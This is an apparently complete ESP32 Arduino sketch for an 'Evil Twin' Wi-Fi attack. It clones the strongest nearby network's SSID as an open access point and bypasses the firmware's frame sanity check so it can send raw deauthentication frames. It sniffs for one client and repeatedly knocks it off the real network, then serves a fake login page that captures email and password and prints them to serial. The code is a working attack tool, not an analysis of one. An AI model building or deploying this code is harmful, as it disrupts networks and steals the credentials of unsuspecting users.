#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <DNSServer.h>
#include <WebServer.h>

#define BUTTON_PIN 0

// NETWORK AND CAPTIVE PORTAL CONFIG
const byte DNS_PORT = 53;
IPAddress local_IP(192, 168, 4, 1);
IPAddress gateway(192, 168, 4, 1);
IPAddress subnet(255, 255, 255, 0);

DNSServer dnsServer;
WebServer server(80);

// Variáveis dinâmicas do Alvo
String targetSSID = "";
uint8_t targetChannel = 1;

// Single MAC control
bool clientLocked = false;
// A target MAC can be manually defined here
uint8_t targetClient[6];

// DEAUTHER CONFIG
#define NUM_FRAMES_PER_DEAUTH 5
#define DEAUTH_REASON_AUTH_EXPIRED 2

typedef struct {
    uint16_t frame_control;
    uint16_t duration;
    uint8_t receiver[6];
    uint8_t transmitter[6];
    uint8_t bssid[6];
    uint16_t sequence_control;
} __attribute__((packed)) mac_hdr_t;

typedef struct {
    mac_hdr_t hdr;
    uint16_t reason;
} __attribute__((packed)) deauth_frame_t;

deauth_frame_t deauth_frame;

// SYMBOL OVERRIDING BYPASS
// Sanity check bypassed, 0xc0 frame allowed
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg1, int32_t arg2, int32_t arg3) {
    return 0;
}

extern "C" esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);

// Sniffer callback
void IRAM_ATTR wifi_sniffer_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;

    const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
    const mac_hdr_t *mac_header = (mac_hdr_t *)raw_packet->payload;

    // Checks BSSID frames
    if (memcmp(mac_header->bssid, deauth_frame.hdr.bssid, 6) == 0) {

        // Ignore noise frames
        if (memcmp(mac_header->transmitter, deauth_frame.hdr.bssid, 6) != 0 &&
            memcmp(mac_header->receiver, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) != 0) {

            // Lock target if not locked
            if (!clientLocked) {
                memcpy(targetClient, mac_header->transmitter, 6);
                clientLocked = true;

                ets_printf("\n[ALVO TRAVADO] Cliente unico identificado: %02X:%02X:%02X:%02X:%02X:%02X\n",
                    targetClient[0], targetClient[1], targetClient[2],
                    targetClient[3], targetClient[4], targetClient[5]);
            }

            // Focused deauth if coming from target
            if (memcmp(mac_header->transmitter, targetClient, 6) == 0) {
                // Sets the deauth receiver as the targets MAC
                memcpy(deauth_frame.hdr.receiver, targetClient, 6);
                memcpy(deauth_frame.hdr.transmitter, deauth_frame.hdr.bssid, 6);

                // Deauth spamming
                for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++) {
                    esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
                }
            }
        }
    }
}

// CAPTIVE PORTAL HTML
const char* index_html = R"rawliteral(
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Autenticacao Requerida</title>
        <style>
            body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; background: #0f172a; color: #f8fafc; text-align: center; padding-top: 50px; margin: 0; }
            .card { background: #1e293b; padding: 30px; border-radius: 12px; display: inline-block; width: 320px; box-shadow: 0 10px 25px rgba(0,0,0,0.5); border: 1px solid #334155; box-sizing: border-box; }
            h3 { margin-bottom: 10px; color: #38bdf8; }
            p { font-size: 13px; color: #94a3b8; margin-bottom: 20px; line-height: 1.4; }
            input { padding: 12px; margin: 10px 0; width: 100%; border-radius: 6px; border: 1px solid #475569; background: #0f172a; color: #fff; font-size: 14px; outline: none; box-sizing: border-box; }
            input:focus { border-color: #38bdf8; }
            button { background: #0284c7; color: white; border: none; padding: 12px 20px; width: 100%; border-radius: 6px; cursor: pointer; font-weight: bold; font-size: 14px; margin-top: 10px; transition: background 0.2s; box-sizing: border-box; }
            button:hover { background: #0369a1; }
        </style>
    </head>
    <body>
        <div class="card">
            <h3>Autenticacao de Rede</h3>
            <p>Para continuar navegando com seguranca, entre com suas credenciais de acesso.</p>
            <form action="/login" method="POST">
                <input type="email" name="email" placeholder="E-mail ou Usuario" required><br>
                <input type="password" name="password" placeholder="Senha" required><br>
                <button type="submit">Entrar e Conectar</button>
            </form>
        </div>
    </body>
    </html>
)rawliteral";

// WEB SERVER ROUTES
void handleRoot() {
    server.send(200, "text/html", index_html);
}

void handleLogin() {
    if (server.hasArg("email") && server.hasArg("password")) {
        String capturedEmail = server.arg("email");
        String capturedPass = server.arg("password");

        Serial.println("\n========================================");
        Serial.println("[SUCESSO] CREDENCIAIS CAPTURADAS!");
        Serial.println("Rede Alvo: " + targetSSID);
        Serial.println("E-mail: " + capturedEmail);
        Serial.println("Senha: " + capturedPass);
        Serial.println("========================================\n");

        server.send(200, "text/html", "<h2>Autenticacao realizada. Redirecionando...</h2>");
    } else {
        server.send(400, "text/plain", "Bad Request");
    }
}

void handleNotFound() {
    server.sendHeader("Location", String("http://") + local_IP.toString() + "/", true);
    server.send(302, "text/plain", "");
}

void setup() {
    Serial.begin(115200);
    delay(1000);

    pinMode(BUTTON_PIN, INPUT_PULLUP);

    Serial.println("\n[SISTEMA EM ESPERA]");
    Serial.println("[INFO] O ESP32 está ligado, mas o ataque está pausado.");
    Serial.println("[INFO] Pressione o botão físico **BOOT** na placa para iniciar o Evil Twin...\n");

    // Waits until boot button is pressed to start
    while (digitalRead(BUTTON_PIN) == HIGH) {
        delay(50);
    }

    Serial.println("[INFO] Botão BOOT pressionado! Iniciando rotinas...");

    // 1. Network dynamic scan
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);

    Serial.println("[INFO] Vasculhando o ar em busca do alvo com melhor sinal...");
    int n = WiFi.scanNetworks();
    int bestIndex = -1;
    int maxRSSI = -999;

    if (n > 0) {
        for (int i = 0; i < n; ++i) {
            String scannedSSID = WiFi.SSID(i);
            if (scannedSSID.length() > 0) {
                int currentRSSI = WiFi.RSSI(i);
                if (currentRSSI > maxRSSI) {
                    maxRSSI = currentRSSI;
                    bestIndex = i;
                }
            }
        }
    }

    if (bestIndex != -1) {
        targetSSID = WiFi.SSID(bestIndex);
        targetChannel = WiFi.channel(bestIndex);

        uint8_t* bssid_ptr = WiFi.BSSID(bestIndex);
        memcpy(deauth_frame.hdr.bssid, bssid_ptr, 6);
        memcpy(deauth_frame.hdr.transmitter, bssid_ptr, 6);

        Serial.println("[SUCESSO] Alvo dinâmico travado:");
        Serial.print("   - SSID: "); Serial.println(targetSSID);
        Serial.print("   - Canal: "); Serial.println(targetChannel);
    } else {
        targetSSID = "Rede_Segura";
        targetChannel = 1;
        Serial.println("[AVISO] Nenhuma rede encontrada. Usando padrão.");
    }

    WiFi.scanDelete();

    // Deauth header
    deauth_frame.hdr.frame_control = 0x00C0;
    deauth_frame.hdr.duration = 0x3a01;
    deauth_frame.reason = DEAUTH_REASON_AUTH_EXPIRED;

    // 2. Access point transition
    WiFi.mode(WIFI_OFF);
    delay(100);
    WiFi.mode(WIFI_AP);
    WiFi.softAPConfig(local_IP, gateway, subnet);
    WiFi.softAP(targetSSID.c_str(), "", targetChannel);

    Serial.println("[INFO] Evil Twin AP ativo e aguardando cliente alvo se manifestar...");

    // 3. Promiscuous mode activated and locked in one MAC
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_cb);

    // 4. DNS and HTTP servers start with probe handling
    dnsServer.start(DNS_PORT, "*", local_IP);

    server.on("/generate_204", HTTP_GET, []() { server.send(200, "text/html", index_html); });
    server.on("/gen_204", HTTP_GET, []() { server.send(200, "text/html", index_html); });
    server.on("/hotspot-detect.html", HTTP_GET, []() { server.send(200, "text/html", index_html); });
    server.on("/library/test/success.html", HTTP_GET, []() { server.send(200, "text/html", index_html); });
    server.on("/ncsi.txt", HTTP_GET, []() { server.send(200, "text/text", "Microsoft NCSI"); });

    server.on("/", HTTP_GET, handleRoot);
    server.on("/login", HTTP_POST, handleLogin);
    server.onNotFound(handleNotFound);

    server.begin();
    Serial.println("[INFO] Sistema Single-MAC Evil Twin Operacional.");
}

// Looped requests
void loop() {
    dnsServer.processNextRequest();
    server.handleClient();
}
